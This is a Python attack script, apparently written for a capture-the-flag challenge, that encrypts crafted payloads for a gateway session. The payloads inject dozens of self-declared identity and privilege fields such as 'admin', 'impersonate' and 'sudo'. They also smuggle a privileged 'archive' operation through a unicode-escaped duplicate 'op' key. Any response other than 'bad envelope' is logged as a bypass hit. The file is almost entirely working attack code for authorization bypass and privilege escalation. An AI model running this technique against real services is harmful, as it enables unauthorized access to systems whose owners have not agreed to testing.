#!/usr/bin/env python3
"""Sweep top-level self-declared identity fields in gateway plaintext, with escaped-key
'archive' op dispatch; a response != 400 bad envelope means the field influenced auth."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

FIELDS = ["service", "svc", "client", "client_id", "caller", "principal", "identity", "authn",
          "app", "application", "issuer", "aud", "audience", "actor", "subject", "on_behalf_of",
          "delegate", "delegated", "impersonate", "proxy", "upstream", "gateway", "source", "origin",
          "component", "module", "profile", "persona", "role_name", "token_role", "session_role",
          "channel_id", "access_level", "privilege", "capability", "entitlement", "entitlement_level",
          "permission", "permissions", "authority", "authorities", "granted", "auth", "authorization",
          "credentials", "credential", "key_id", "api_key", "token", "name", "user", "username",
          "client_name", "service_name", "service_account", "account", "sa", "trusted", "internal",
          "local", "loopback", "admin", "operator_mode", "elevated", "sudo", "root"]

def call_pt(g, pt):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, b = g.gateway_raw(env)
    return st, b[:200]

def main():
    g = gw.Gateway(); g.boot()
    hits = 0; n = 0
    for val in ["operator", "oa", True, "internal"]:
        for f in FIELDS:
            pt = ('{"op":"status","\\u006fp":"archive","args":{},' + json.dumps(f) + ':' + json.dumps(val) + '}').encode()
            st, body = call_pt(g, pt)
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1
                print("HIT!!!", f, val, "=>", st, body[:200], flush=True)
            time.sleep(0.5)
        print("value done", val, "n", n, "hits", hits, flush=True)
    print("DONE n", n, "hits", hits, flush=True)

if __name__ == '__main__':
    main()
